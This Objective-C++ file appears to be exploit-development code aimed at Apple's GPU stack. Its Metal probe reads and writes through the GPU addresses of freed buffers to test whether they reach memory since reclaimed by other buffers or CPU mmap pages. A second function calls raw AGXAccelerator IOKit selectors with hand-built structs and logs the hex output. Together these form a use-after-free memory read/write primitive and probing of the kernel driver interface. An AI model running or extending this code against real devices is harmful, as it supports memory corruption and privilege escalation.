#import <Foundation/Foundation.h>
#import <Metal/Metal.h>
#import <IOSurface/IOSurfaceRef.h>
extern "C" {
IOSurfaceRef IOSurfaceCreate(CFDictionaryRef properties);
uint32_t IOSurfaceGetID(IOSurfaceRef surface);
size_t IOSurfaceGetAllocSize(IOSurfaceRef surface);
}
#import <IOKit/IOKitLib.h>
#import <mach/mach.h>
#include <sys/mman.h>
#include <unistd.h>
#include <vector>
#include <cstring>
#include <cstdio>

static NSString* const kEVShader = @R"MSL(
#include <metal_stdlib>
using namespace metal;

kernel void ev_store(const device uint64_t* addrs [[buffer(0)]],
                     constant uint32_t& baseValue [[buffer(1)]],
                     constant uint32_t& count [[buffer(2)]],
                     uint tid [[thread_position_in_grid]]) {
    if (tid >= count) return;
    device atomic_uint* p = (device atomic_uint*)(uintptr_t)addrs[tid];
    atomic_exchange_explicit(p, baseValue + tid, memory_order_relaxed);
}
kernel void ev_probe_rw(const device uint64_t* addrs [[buffer(0)]],
                        constant uint32_t& baseValue [[buffer(1)]],
                        constant uint32_t& count [[buffer(2)]],
                        device uint32_t* outVals [[buffer(3)]],
                        uint tid [[thread_position_in_grid]]) {
    if (tid >= count) return;
    device atomic_uint* p = (device atomic_uint*)(uintptr_t)addrs[tid];
    atomic_exchange_explicit(p, baseValue + tid, memory_order_relaxed);
    outVals[tid] = atomic_fetch_add_explicit(p, (uint)0, memory_order_relaxed);
}
kernel void ev_read(const device uint64_t* addrs [[buffer(0)]],
                    constant uint32_t& count [[buffer(2)]],
                    device uint32_t* outVals [[buffer(3)]],
                    uint tid [[thread_position_in_grid]]) {
    if (tid >= count) return;
    device atomic_uint* p = (device atomic_uint*)(uintptr_t)addrs[tid];
    outVals[tid] = atomic_fetch_add_explicit(p, (uint)0, memory_order_relaxed);
}
)MSL";

namespace {
struct EvRunner {
    id<MTLDevice> dev;
    id<MTLComputePipelineState> pStore, pRW, pRead;
    id<MTLBuffer> ab, outB, dummy;
    id<MTLResidencySet> rsDummy;
    id<MTLCommandQueue> q;
    bool init(uint32_t pages) {
        dev = MTLCreateSystemDefaultDevice();
        NSError* err = nil;
        id<MTLLibrary> lib = [dev newLibraryWithSource:kEVShader options:nil error:&err];
        if (!lib) { NSLog(@"EV_MSL_ERR %@", err); return false; }
        pStore = [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"ev_store"] error:&err];
        pRW = [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"ev_probe_rw"] error:&err];
        pRead = [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"ev_read"] error:&err];
        if (!pStore || !pRW || !pRead) return false;
        ab = [dev newBufferWithLength:pages*8 options:MTLResourceStorageModeShared];
        outB = [dev newBufferWithLength:pages*4 options:MTLResourceStorageModeShared];
        dummy = [dev newBufferWithLength:16384 options:MTLResourceStorageModeShared];
        MTLResidencySetDescriptor* rd = [MTLResidencySetDescriptor new]; rd.initialCapacity = 1;
        rsDummy = [dev newResidencySetWithDescriptor:rd error:nil];
        [rsDummy addAllocation:dummy]; [rsDummy commit];
        q = [dev newCommandQueue];
        return q != nil;
    }
    int runStore(const std::vector<uint64_t>& vas, uint32_t base, id<MTLBuffer> declaredBuf) {
        uint32_t n = (uint32_t)vas.size();
        memcpy(ab.contents, vas.data(), n*8);
        id<MTLCommandBuffer> cb = [q commandBuffer];
        id<MTLComputeCommandEncoder> e = [cb computeCommandEncoder];
        [e setComputePipelineState:pStore];
        [e setBuffer:ab offset:0 atIndex:0];
        [e setBytes:&base length:4 atIndex:1];
        [e setBytes:&n length:4 atIndex:2];
        if (declaredBuf) [e useResource:declaredBuf usage:MTLResourceUsageWrite];
        [e dispatchThreads:MTLSizeMake(n,1,1) threadsPerThreadgroup:MTLSizeMake(n > 64 ? 64 : n,1,1)];
        [e endEncoding];
        if (!declaredBuf) [cb useResidencySet:rsDummy];
        [cb commit]; [cb waitUntilCompleted];
        return cb.status == MTLCommandBufferStatusCompleted ? 1 : 0;
    }
    int runRead(const std::vector<uint64_t>& vas, uint32_t* outVals) {
        uint32_t n = (uint32_t)vas.size();
        memcpy(ab.contents, vas.data(), n*8);
        memset(outB.contents, 0xFF, n*4);
        id<MTLCommandBuffer> cb = [q commandBuffer];
        id<MTLComputeCommandEncoder> e = [cb computeCommandEncoder];
        [e setComputePipelineState:pRead];
        [e setBuffer:ab offset:0 atIndex:0];
        [e setBytes:&n length:4 atIndex:2];
        [e setBuffer:outB offset:0 atIndex:3];
        [e dispatchThreads:MTLSizeMake(n,1,1) threadsPerThreadgroup:MTLSizeMake(n > 64 ? 64 : n,1,1)];
        [e endEncoding];
        [cb useResidencySet:rsDummy];
        [cb commit]; [cb waitUntilCompleted];
        if (cb.status == MTLCommandBufferStatusCompleted) { memcpy(outVals, outB.contents, n*4); return 1; }
        return 0;
    }
    int runRW(const std::vector<uint64_t>& vas, uint32_t base, uint32_t* outVals) {
        uint32_t n = (uint32_t)vas.size();
        if (!n) return 1;
        memcpy(ab.contents, vas.data(), n*8);
        id<MTLCommandBuffer> cb = [q commandBuffer];
        id<MTLComputeCommandEncoder> e = [cb computeCommandEncoder];
        [e setComputePipelineState:pRW];
        [e setBuffer:ab offset:0 atIndex:0];
        [e setBytes:&base length:4 atIndex:1];
        [e setBytes:&n length:4 atIndex:2];
        [e setBuffer:outB offset:0 atIndex:3];
        [e dispatchThreads:MTLSizeMake(n,1,1) threadsPerThreadgroup:MTLSizeMake(n > 64 ? 64 : n,1,1)];
        [e endEncoding];
        [cb useResidencySet:rsDummy];
        [cb commit]; [cb waitUntilCompleted];
        if (cb.status == MTLCommandBufferStatusCompleted) { memcpy(outVals, outB.contents, n*4); return 1; }
        return 0;
    }
};
}

// holdMode 0: varied-size Metal buffers; 1: Private Metal buffers varied-size
extern "C" NSString* UATRunCacheEvictProbe(uint32_t holdMode, uint32_t victimBytes, uint32_t holdCount,
                                            uint32_t mmapCount, uint32_t trials, uint32_t writeMode) {
    @autoreleasepool {
        uint32_t pages = victimBytes / 16384;
        EvRunner r;
        if (!r.init(pages)) return @"EVICT_INIT_FAIL";

        uint32_t warmOK = 0, preReadOK = 0, relGone = 0;
        uint32_t readOK = 0, readFault = 0, firstFaultT = UINT32_MAX, warmOKAfterFault = 0;
        uint32_t outWarm = 0, outHoldCanary = 0, outMmapCanary = 0, outZero = 0, outOther = 0;
        uint32_t tWithHoldCanary = 0, tWithMmapCanary = 0, tFault = 0;
        // cross-VA stale: V1 page read hold canary, and V1 page is NOT inside any held buffer VA range
        uint32_t crossVaHoldHits = 0;
        uint32_t gwQual = 0, gwCBOK = 0, mmapWriteHits = 0;
        uint64_t firstCrossOldVA = 0, firstCrossHoldVA = 0;
        int hadFault = 0;

        for (uint32_t t = 0; t < trials; ++t) {
            uint32_t warmBase = 0x10000000u + t * 0x10000u;
            uint32_t magicBase = 0x70000000u + t * 0x10000u;
            uint64_t V0 = 0;
            __weak id<MTLBuffer> wb = nil;
            {
                @autoreleasepool {
                    {
                        id<MTLBuffer> v = [r.dev newBufferWithLength:victimBytes options:MTLResourceStorageModeShared];
                        wb = v;
                        V0 = v.gpuAddress;
                        std::vector<uint64_t> vas(pages);
                        for (uint32_t i = 0; i < pages; ++i) vas[i] = V0 + (uint64_t)i*16384;
                        if (r.runStore(vas, warmBase, v)) {
                            volatile uint32_t* cp = (volatile uint32_t*)v.contents;
                            BOOL ok = YES;
                            for (uint32_t i = 0; i < pages; ++i) if (cp[i*4096] != warmBase + i) ok = NO;
                            if (ok) { warmOK++; if (hadFault) warmOKAfterFault++; }
                        }
                        std::vector<uint32_t> pre(pages, 0);
                        if (r.runRead(vas, pre.data())) {
                            BOOL ok = YES;
                            for (uint32_t i = 0; i < pages; ++i) if (pre[i] != warmBase + i) ok = NO;
                            if (ok) preReadOK++;
                        }
                        v = nil;
                    }
                }
                if (wb == nil) relGone++;
            }

            // Hold alive reclaim buffers + CPU mmap spray
            NSMutableArray<id<MTLBuffer>>* held = [NSMutableArray arrayWithCapacity:holdCount];
            std::vector<uint64_t> hStart(holdCount, 0), hEnd(holdCount, 0);
            std::vector<void*> maps(mmapCount, MAP_FAILED);
            for (uint32_t j = 0; j < holdCount; ++j) {
                // Varied sizes (multiples of 16KB so page offsets stay clean) to avoid exact-VA slot reuse
                uint64_t rsize = victimBytes + (uint64_t)((j * 7) % 16) * 16384ULL + 32768ULL;
                MTLResourceOptions opt = MTLResourceStorageModeShared;
                if (holdMode == 1) opt = MTLResourceStorageModePrivate;
                id<MTLBuffer> rb = [r.dev newBufferWithLength:rsize options:opt];
                if (!rb) break;
                hStart[j] = rb.gpuAddress;
                hEnd[j] = rb.gpuAddress + rsize;
                if (holdMode == 0) {
                    volatile uint32_t* p = (volatile uint32_t*)rb.contents;
                    uint32_t rPages = (uint32_t)(rsize / 16384);
                    for (uint32_t i = 0; i < rPages; ++i) {
                        // canary: 0x40000000 | (j << 10) | i (i < 1024 pages fits)
                        p[i*4096] = 0x40000000u | ((j & 0x3FFu) << 10) | (i & 0x3FFu);
                    }
                }
                [held addObject:rb];
            }
            for (uint32_t j = 0; j < mmapCount; ++j) {
                void* mp = mmap(NULL, victimBytes, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
                maps[j] = mp;
                if (mp != MAP_FAILED) {
                    volatile uint32_t* p = (volatile uint32_t*)mp;
                    for (uint32_t i = 0; i < pages; ++i) {
                        p[i*4096] = 0x60000000u | ((j & 0xFFFu) << 12) | (i & 0xFFFu);
                    }
                }
            }

            std::vector<uint64_t> vas(pages);
            for (uint32_t i = 0; i < pages; ++i) vas[i] = V0 + (uint64_t)i*16384;
            std::vector<uint32_t> vals(pages, 0);
            bool tHold = false, tMap = false;
            std::vector<bool> mapMatched(pages, false);
            if (r.runRead(vas, vals.data())) {
                readOK++;
                for (uint32_t i = 0; i < pages; ++i) {
                    uint32_t v = vals[i];
                    if (v == warmBase + i) { outWarm++; continue; }
                    if (v == 0) { outZero++; continue; }
                    if ((v & 0xF0000000u) == 0x40000000u) {
                        uint32_t j = (v >> 10) & 0x3FFu;
                        uint32_t idx = v & 0x3FFu;
                        if (j < held.count) {
                            id<MTLBuffer> rb = held[j];
                            volatile uint32_t* p = (volatile uint32_t*)rb.contents;
                            if ((uint64_t)idx*4096 + 4 <= rb.length && p[idx*4096] == v) {
                                outHoldCanary++; tHold = true;
                                uint64_t vaddr = vas[i];
                                BOOL insideVA = NO;
                                for (uint32_t k = 0; k < held.count; ++k) {
                                    if (vaddr >= hStart[k] && vaddr + 4 <= hEnd[k]) { insideVA = YES; break; }
                                }
                                if (!insideVA) {
                                    crossVaHoldHits++;
                                    if (firstCrossOldVA == 0) { firstCrossOldVA = vaddr; firstCrossHoldVA = rb.gpuAddress + (uint64_t)idx*16384; }
                                }
                            }
                        }
                        continue;
                    }
                    if ((v & 0xF0000000u) == 0x60000000u) {
                        uint32_t j = (v >> 12) & 0xFFFu;
                        uint32_t idx = v & 0xFFFu;
                        if (j < mmapCount && idx < pages && maps[j] != MAP_FAILED) {
                            volatile uint32_t* mp = (volatile uint32_t*)maps[j];
                            if (mp[idx*4096] == v) {
                                outMmapCanary++; mapMatched[i] = true; tMap = true;
                                continue;
                            }
                        }
                    }
                    outOther++;
                }
            } else {
                readFault++; tFault++; hadFault = 1;
                if (firstFaultT == UINT32_MAX) firstFaultT = t;
            }
            if (tHold) tWithHoldCanary++;
            if (tMap) tWithMmapCanary++;

            if (writeMode == 1 && tMap) {
                std::vector<uint64_t> qvas;
                for (uint32_t i = 0; i < pages; ++i) if (mapMatched[i]) qvas.push_back(vas[i]);
                gwQual += (uint32_t)qvas.size();
                if (!qvas.empty() && r.runRW(qvas, magicBase, vals.data())) {
                    gwCBOK++;
                    for (uint32_t j = 0; j < mmapCount; ++j) {
                        if (maps[j] == MAP_FAILED) continue;
                        volatile uint32_t* mp = (volatile uint32_t*)maps[j];
                        for (uint32_t i = 0; i < pages; ++i) {
                            uint32_t got = mp[i*4096];
                            if (got >= magicBase && got < magicBase + qvas.size()) mmapWriteHits++;
                        }
                    }
                }
            }

            for (uint32_t j = 0; j < mmapCount; ++j) if (maps[j] != MAP_FAILED) munmap(maps[j], victimBytes);
            for (id<MTLBuffer> rb in held) [rb setPurgeableState:MTLPurgeableStateEmpty];
            [held removeAllObjects];
        }

        return [NSString stringWithFormat:
            @"EVICT hMode=%u size=%u hold=%u mmap=%u wMode=%u trials=%u | warmOK=%u preReadOK=%u relGone=%u | "
             "readOK=%u readFault=%u tFault=%u firstFaultT=%u warmAfterFault=%u | "
             "outWarm=%u outHoldCanary=%u crossVaHold=%u outMmapCanary=%u outZero=%u outOther=%u tHold=%u tMmap=%u | "
             "gwQual=%u gwCBOK=%u mmapWriteHits=%u | firstCross=(old0x%llx hold0x%llx)",
            holdMode, victimBytes, holdCount, mmapCount, writeMode, trials,
            warmOK, preReadOK, relGone, readOK, readFault, tFault, firstFaultT, warmOKAfterFault,
            outWarm, outHoldCanary, crossVaHoldHits, outMmapCanary, outZero, outOther, tWithHoldCanary, tWithMmapCanary,
            gwQual, gwCBOK, mmapWriteHits, firstCrossOldVA, firstCrossHoldVA];
    }
}

static NSString* DumpHex(const uint8_t* p, size_t n) {
    NSMutableString* s = [NSMutableString string];
    for (size_t i = 0; i < n; i += 8) {
        uint64_t v = 0; memcpy(&v, p + i, (i + 8 <= n) ? 8 : (n - i));
        [s appendFormat:@"%02zx:%llx ", i, (unsigned long long)v];
    }
    return s;
}

extern "C" NSString* UATRunRawSelectorProbe2(void) {
    @autoreleasepool {
        NSMutableString* out = [NSMutableString string];
        io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));
        io_connect_t conn = IO_OBJECT_NULL;
        kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 1, &conn);
        [out appendFormat:@"open kr=0x%x conn=0x%x\n", kr, conn];
        if (kr != KERN_SUCCESS) return out;

        // Try creating a raw command queue first (sel 6)
        uint8_t qIn[0x408] = {0}, qOut[64] = {0};
        size_t qOutSz = sizeof(qOut);
        kern_return_t krQ = IOConnectCallStructMethod(conn, 6, qIn, sizeof(qIn), qOut, &qOutSz);
        uint64_t qid64 = 0; memcpy(&qid64, qOut, 8);
        [out appendFormat:@"sel6 kr=0x%x outSz=%zu %@\n", krQ, qOutSz, DumpHex(qOut, qOutSz > 32 ? 32 : qOutSz)];

        // Try type=0 variants
        uint32_t var14[4] = {0, 0x2000, 0x14, 0x2014};
        for (int vi = 0; vi < 4; ++vi) {
            uint8_t in[88] = {0}, stOut[256] = {0};
            uint64_t len = 65536; memcpy(in + 0x48, &len, 8);
            memcpy(in + 0x14, &var14[vi], 4);
            uint32_t cm = 1; memcpy(in + 0x30, &cm, 4);
            size_t outSz = sizeof(stOut);
            kr = IOConnectCallStructMethod(conn, 8, in, sizeof(in), stOut, &outSz);
            uint32_t rid = 0; memcpy(&rid, stOut + 0x24, 4);
            if (!rid) memcpy(&rid, stOut, 4);
            [out appendFormat:@"sel8 f14=0x%x kr=0x%x rid=0x%x %@\n", var14[vi], kr, rid, DumpHex(stOut, outSz > 96 ? 96 : outSz)];
            if (kr == KERN_SUCCESS && rid) {
                uint64_t inSc[1] = {rid};
                IOConnectCallScalarMethod(conn, 9, inSc, 1, NULL, NULL);
            }
        }

        // IOSurface path type=0x82
        NSDictionary* props = @{@"Width": @256, @"Height": @256, @"BytesPerElement": @4};
        IOSurfaceRef sref = IOSurfaceCreate((__bridge CFDictionaryRef)props);
        if (sref) {
            uint32_t sid = IOSurfaceGetID(sref);
            size_t asz = IOSurfaceGetAllocSize(sref);
            [out appendFormat:@"IOSurface id=0x%x allocSize=%zu\n", sid, asz];
            uint32_t f14s[2] = {0u, 0x2000u};
            for (int fi = 0; fi < 2; ++fi) {
                uint32_t f14 = f14s[fi];
                uint8_t in[88] = {0}, stOut[256] = {0};
                uint32_t type = 0x82; memcpy(in, &type, 4);
                memcpy(in + 0x14, &f14, 4);
                memcpy(in + 0x38, &sid, 4);
                uint32_t plane = 0; memcpy(in + 0x3c, &plane, 4);
                uint64_t len = asz; memcpy(in + 0x48, &len, 8);
                memcpy(in + 0x40, &len, 8);
                size_t outSz = sizeof(stOut);
                kr = IOConnectCallStructMethod(conn, 8, in, sizeof(in), stOut, &outSz);
                uint32_t rid = 0; memcpy(&rid, stOut + 0x24, 4);
                if (!rid) memcpy(&rid, stOut, 4);
                [out appendFormat:@"sel8 IOS f14=0x%x kr=0x%x rid=0x%x outSz=%zu %@\n", f14, kr, rid, outSz, DumpHex(stOut, outSz > 128 ? 128 : outSz)];
                if (kr == KERN_SUCCESS && rid) {
                    uint64_t inSc[1] = {rid};
                    uint32_t stIn[3] = {2, 0, 0};
                    uint64_t outSc[1] = {0}; uint32_t outScCnt = 1;
                    kern_return_t kr26 = IOConnectCallMethod(conn, 26, inSc, 1, stIn, 12, outSc, &outScCnt, NULL, NULL);
                    uint32_t stIn1[3] = {1, 0, 0}; uint64_t outSc1[1] = {0}; outScCnt = 1;
                    kern_return_t kr26b = IOConnectCallMethod(conn, 26, inSc, 1, stIn1, 12, outSc1, &outScCnt, NULL, NULL);
                    kern_return_t kr9 = IOConnectCallScalarMethod(conn, 9, inSc, 1, NULL, NULL);
                    [out appendFormat:@"  sel26(2) kr=0x%x out=%llu; sel26(1) kr=0x%x out=%llu; sel9 kr=0x%x\n",
                        kr26, (unsigned long long)outSc[0], kr26b, (unsigned long long)outSc1[0], kr9];
                }
            }
            CFRelease(sref);
        }
        if (krQ == KERN_SUCCESS && qid64) {
            uint64_t qid = (uint32_t)qid64;
            IOConnectCallScalarMethod(conn, 7, &qid, 1, NULL, NULL);
        }
        IOServiceClose(conn);
        IOObjectRelease(svc);
        return out;
    }
}
